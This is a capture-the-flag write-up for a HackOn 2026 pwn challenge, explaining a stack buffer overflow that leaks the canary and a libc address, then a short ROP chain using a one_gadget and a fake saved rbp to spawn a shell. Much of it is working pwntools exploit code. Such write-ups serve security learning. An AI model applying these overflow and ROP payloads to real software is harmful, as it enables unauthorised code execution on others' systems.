---
title: "Plin plin plon"
date: 2026-02-24T12:58:00
draft: false
owner: "pwn_figueron"
permissions: "-rwxr-xr-x"
filesize: "24KB"
icon: "terminal"
type: "file"
tags: ["pwn", "easy"]
---

# Intro

This was a challenge from HackOn 2026 CTF created by @lokete. It involved a **buffer overflow** vulnerability that allowed us to leak the stack canary and a libc address. With both leaks, we were able to compute the libc base and craft a **ret2libc** attack using a {{<inlineCode>}}one_gadget{{</inlineCode>}} to spawn a shell. 

# Leaking canary

Looking at the code given from ghidra, we can see that there is a **buffer overflow** vulnerability in the *plin()* function:

```C
void plin(void)

{
  int iVar1;
  long in_FS_OFFSET;
  char local_68 [88];
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  while( true ) {
    read(0,local_68,0x80);
    iVar1 = strcmp(local_68,"plin plin plon");
    if (iVar1 == 0) break;
    puts(local_68);
  }
  if (local_10 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return;
}
```

This function runs in a loop and keeps reading and echoing user input into a local buffer. Each iteration reads 0x80 (128) bytes into a buffer that is only 88 bytes long. The loop stops when the user inputs the string "plin plin plon".

Leaking the canary is quite straightforward. Since the program echoes our input back, we can overflow the buffer just enough to overwrite the first byte of the canary.  

The stack canary always starts with a null byte {{<inlineCode>}}\x00{{</inlineCode>}}. By sending 89 bytes, we overwrite that first null byte with a non‑zero value so that when the program prints our input, it continues past the original buffer boundary and leaks the remaining 7 bytes of the canary.

```python
io.send(b"A" * 89)
io.recvuntil(b"A" * 89)
canary = u64(b"\x00" + io.recv(7))
log.success(f"canario: {hex(canary)}")
```


# Leaking libc

The next step is to leak a libc address in order to calculate the libc base. Since the *plin()* function runs in a loop, we can perform a second overflow to leak pointers remaining on the stack from previous function calls.

By inspecting the stack with {{<inlineCode>}}PWNDBG{{</inlineCode>}}, we can identify a frame that eventually reaches libc. In particular, there is a saved return address pointing to {{<inlineCode>}}__libc_start_main+128{{</inlineCode>}}. This address is not directly reachable with a single 128‑byte overflow, since it lies deeper in the caller’s stack frame. However, just before this return address, there is a saved base pointer at a fixed offset from the libc address that we can leak.

Leaking {{<inlineCode>}}0x7ffff7c29d90{{</inlineCode>}}, which is at a constant offset from {{<inlineCode>}}__libc_start_main+128{{</inlineCode>}}, allows us to calculate the libc base reliably.

<p> <img src="/assets/img/challengesImgs/Plin_plin_plon/2026-02-24_18h19_08.png" alt="Stack layout showing the saved RBP and return address" style="display: block; margin: auto;"/> </p>

Since this saved RBP likely belongs to another libc function not explicitly identified by {{<inlineCode>}}PWNDBG{{</inlineCode>}}, its constant offset relative to {{<inlineCode>}}__libc_start_main{{</inlineCode>}} is sufficient for calculating the libc base.

```python 
io.send(b"B"*(88+8*4))
io.recvuntil(b"B"*(88+8*4))
none_leak = io.recv(6)
none_leak = u64(none_leak.ljust(8, b"\x00"))
log.success(f"None: {hex(none_leak)}")
libc_leak = none_leak + 176 
log.success(f"Libc: {hex(libc_leak)}")
libc.address = libc_leak - libc.sym['__libc_start_main'] - 0x80
log.success(f"Libc base: {hex(libc.address)}")
```


# Setting up the ROP chain

Now that we have the canary and the libc base, we can build the ROP chain to spawn a shell.

My first idea was to use a {{<inlineCode>}}one_gadget{{</inlineCode>}}. However, every {{<inlineCode>}}one_gadget{{</inlineCode>}} I found had constraints that were not satisfied in the current stack state.

<p>
  <img src="/assets/img/challengesImgs/Plin_plin_plon/2026-02-24_18h31_55.png" 
  alt="Descripción" style="display: block; margin: auto;"/>
</p>

Since we only have 40 bytes available for the ROP chain, building a full manual **ret2libc** chain (setting up {{<inlineCode>}}rdi{{</inlineCode>}}, {{<inlineCode>}}rsi{{</inlineCode>}}, {{<inlineCode>}}rdx{{</inlineCode>}}, etc.) was not possible, as there simply wasn't enough space to fit all the required gadgets while keeping the stack properly aligned.

Up until now, every time I used a {{<inlineCode>}}one_gadget{{</inlineCode>}}, the constraints happened to be satisfied “by default”, so I never had to think about setting them up manually. After several failed attempts at crafting a traditional ROP chain, I decided to give it a go and try to satisfy the constraints of a {{<inlineCode>}}one_gadget{{</inlineCode>}} manually.

The {{<inlineCode>}}one_gadget{{</inlineCode>}} I chose had the following constraints:

```bash
0xebc88 execve("/bin/sh", rsi, rdx)
constraints:
  address rbp-0x78 is writable
  [rsi] == NULL || rsi == NULL || rsi is a valid argv
  [rdx] == NULL || rdx == NULL || rdx is a valid envp
```

Really not that difficult contstraints, but because I haven't done this before, it wasnt my first approach. This simple code make the work for setting up {{<inlineCode>}}rsi{{</inlineCode>}}, as {{<inlineCode>}}rdx{{</inlineCode>}} was already **NULL** in the stack:

```python
rop = ROP(libc)
one_gadget_offset = 0xebc88 
final_gadget = libc.address + one_gadget_offset
POP_RSI = rop.find_gadget(['pop rsi', 'ret'])[0]

payload  = b"plin plin plon\x00"
payload += b"A" * (88 - len(payload))
payload += p64(canary)
payload += p64(POP_RSI)
payload += p64(0)
payload += p64(final_gadget)
```

# Handling the "leave; ret"

When we send the payload, we overwrite the return address of the *plin()* function with the address of our {{<inlineCode>}}one_gadget{{</inlineCode>}}. However, there is a problem: the last instructions of *plin()* are {{<inlineCode>}}leave ; ret{{</inlineCode>}}, meaning that before returning to our {{<inlineCode>}}one_gadget{{</inlineCode>}}, the function executes {{<inlineCode>}}leave{{</inlineCode>}}. This instruction does two things: it sets {{<inlineCode>}}rsp{{</inlineCode>}} to the value of {{<inlineCode>}}rbp{{</inlineCode>}} and then pops the top of the stack into {{<inlineCode>}}rbp{{</inlineCode>}}.

If we overwrite the saved {{<inlineCode>}}rbp{{</inlineCode>}} with an invalid value (for example {{<inlineCode>}}0x00{{</inlineCode>}}), the program crashes while executing {{<inlineCode>}}leave{{</inlineCode>}} before reaching the {{<inlineCode>}}one_gadget{{</inlineCode>}}. If {{<inlineCode>}}rbp{{</inlineCode>}} does not contain a valid mapped address, execution stops immediately.

To prevent this, we need to provide a valid value as the saved {{<inlineCode>}}rbp{{</inlineCode>}}. It doesn’t need to point to anything specific for our **ROP chain**, just to a valid mapped address so that the {{<inlineCode>}}leave{{</inlineCode>}} instruction can complete safely.

A convenient choice is {{<inlineCode>}}libc.sym['environ']{{</inlineCode>}}, which points to the environment variables stored on the stack. Since we already know the libc base, we can calculate its address and use it as a valid target. By placing it as a fake {{<inlineCode>}}rbp{{</inlineCode>}}, the {{<inlineCode>}}leave ; ret{{</inlineCode>}} sequence completes successfully and our {{<inlineCode>}}one_gadget{{</inlineCode>}} is executed, giving us a shell.

```python
rop = ROP(libc)
one_gadget_offset = 0xebc88 
final_gadget = libc.address + one_gadget_offset
POP_RSI = rop.find_gadget(['pop rsi', 'ret'])[0]
fake_rbp = libc.sym['environ']

payload  = b"plin plin plon\x00"
payload += b"A" * (88 - len(payload))
payload += p64(canary)
payload += p64(fake_rbp)
payload += p64(POP_RSI)
payload += p64(0)
payload += p64(final_gadget)
```

# Exploit

Full exploit can be found [here](https://github.com/F1gueron/writeups/blob/main/pwn/hackon2026/plin_plin_plonSolver.py)